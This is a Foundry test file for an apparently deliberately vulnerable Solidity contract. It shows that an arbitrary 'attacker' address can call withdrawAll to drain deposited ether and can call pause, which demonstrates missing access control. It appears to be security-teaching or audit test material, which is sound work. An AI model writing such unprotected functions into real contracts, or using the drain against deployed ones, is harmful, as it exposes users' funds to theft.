// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.13;

import "forge-std/Test.sol";
import "../src/VulnerableAccessControl.sol";

contract AccessControlTest is Test {
    VulnerableAccessControl public target;
    address owner = makeAddr("owner");
    address attacker = makeAddr("attacker");

    function setUp() public {
        vm.prank(owner);
        target = new VulnerableAccessControl();

        vm.deal(owner, 10 ether);
        vm.prank(owner);
        target.deposit{value: 10 ether}();
    }

    function testAnyoneCanWithdraw() public {
        uint256 attackerBalanceBefore = attacker.balance;

        vm.prank(attacker);
        target.withdrawAll();

        assertGt(attacker.balance, attackerBalanceBefore);
        assertEq(address(target).balance, 0);
    }

    function testAnyoneCanPause() public {
        vm.prank(attacker);
        target.pause();
        assertEq(target.paused(), true);
    }
}
